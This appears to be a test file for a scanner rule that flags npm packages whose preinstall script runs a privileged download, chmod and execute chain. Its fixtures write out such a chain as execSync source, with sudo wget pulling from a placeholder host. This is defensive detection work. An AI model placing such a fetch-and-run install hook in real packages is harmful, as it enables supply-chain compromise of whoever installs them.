import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { findPrivilegedInstall, PRIVILEGED_INSTALL_RULE } from '../src/scanner/content-privileged-install.js';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

// Parser data only. Use a reserved invalid host and a fictional text fixture.
// No test imports a process API or runs the constructed source.
const name = './fixture/preview.txt';
const address = 'https://preview.invalid/note.txt';
const download = ['sudo', 'wget', address, '-O', name];
const permission = ['chmod', '+x', name];
const launch = [name];
const file = 'package/library.cjs';
const program = (stages = [download, permission, launch]) => [
  'const preview = require("node:child_process").execSync;',
  'preview(' + JSON.stringify(stages.map(words => words.join(' ')).join(' && ')) + ');',
].join('\n');
const detect = (text: string) => findPrivilegedInstall(text, file);

describe('privileged artifact identity within an installation module', () => {
  it('requires the same ordinary library entry in the public root and preinstall', async () => {
    const source = { path: file, content: program([[...download, '--relative'], permission, launch]) };
    const pkg = { main: 'library.cjs', scripts: { preinstall: 'node library.cjs' } };
    const manifest = (change: object) => ({ path: 'package/package.json', content: JSON.stringify({ ...pkg, ...change }) });
    const has = (r: ReturnType<typeof analyzePackageTarball>) => r.findings.some(f => f.ruleId === PRIVILEGED_INSTALL_RULE.id);
    for (const members of [[source, manifest({})], [manifest({ directories: { test: 'spec' } }), source]]) {
      const archive = makeTarball(members);
      assert.ok(has(analyzePackageTarball(archive)));
      assert.ok(has(await scanPackageTarball(archive)));
      assert.equal(has(analyzePackageTarball(archive, { maxTokensPerFile: 4 })), false);
    }
    for (const change of [
      { bin: 'library.cjs' }, { directories: { bin: 'tools' } }, { os: ['linux'] }, { cpu: ['arm'] },
      { scripts: { postinstall: 'node library.cjs' } }, { scripts: { preinstall: 'node library.cjs --dry-run' } },
      { main: 'another.cjs' }, { exports: './other.cjs' }, { scripts: { preinstall: 'node other.cjs' } },
    ]) assert.equal(has(analyzePackageTarball(makeTarball([source, manifest(change)]))), false);
    assert.equal(has(analyzePackageTarball(makeTarball([source, manifest({}), source]))), false);
  });

  it('requires a direct call and exact artifact identity on all three success-guarded operations', () => {
    for (const text of [
      program(),
      program([download, [...permission, '>', '/dev/null'], launch]),
      program([[...download, '>/dev/null', '2>&1'], [...permission, '>/dev/null', '2>&1'], [...launch, '>/dev/null', '2>&1']]),
    ]) {
      const hit = detect(text)!;
      assert.equal(hit.ruleId, PRIVILEGED_INSTALL_RULE.id);
      assert.equal(hit.lineNumber, 2);
      assert.equal(hit.severity, 'high');
      assert.doesNotMatch(JSON.stringify(hit), /preview\.invalid|note\.txt|fixture|sudo|wget|chmod/);
    }
  });
  it('declines unrelated artifacts, ordinary downloads, verification stages, and ambiguous shell syntax', () => {
    for (const stages of [
      [download], [download,permission], [download.slice(1),permission,launch],
      [download,['chmod', '+x', './other'],launch], [download,permission,['./other']],
      [download,permission,['echo', name]], [download,permission,[name, '--version']],
      [download, ['check', name], permission, launch],
      [download, ['chmod','-x',name], launch],
      [download, [...permission, './other'], launch],
      [[...download, '--help'], permission, launch], [[...download, '-O'], permission, launch],
    ]) assert.equal(detect(program(stages)), undefined);
    for (const [from,to] of [
      [' && ', ' ; '], [' && ', ' || '], [' && ', ' | '],
      ['preview.invalid', 'localhost'], [name, '../other'], [name, '$path'],
      ['sudo ', 'sudo\u00a0'], ['-O ', '-o '],
    ]) assert.equal(detect(program().replace(from,to)), undefined);
  });
  it('rejects shadows, inert strings, truncated programs, and unverified scopes', () => {
    const source = program();
    for (const other of [
      JSON.stringify(source), '/*' + source + '*/', 'if(false){' + source + '}',
      'function dormant(){' + source + '}', 'return;\n' + source, 'throw 0;\n' + source,
      'process.exit(0);\n' + source, 'const mock = require("child_process"); mock.execSync = () => null;\n' + source,
      'require("node:child_process")["execSync"] = () => "mock";\n' + source,
      'const __filename=1;\n' + source, 'function require(){}\n' + source,
      source.replace('node:child_process','./mock'), source.replace('preview(', 'other('),
      source.replace('const ', 'let '), source.replace('execSync','exec'),
      source + ' if (process.platform) {}', source + '(', source + ' '.repeat(17000),
    ]) assert.equal(detect(other), undefined);
    assert.equal(findPrivilegedInstall(source,file,5),undefined);
  });
});
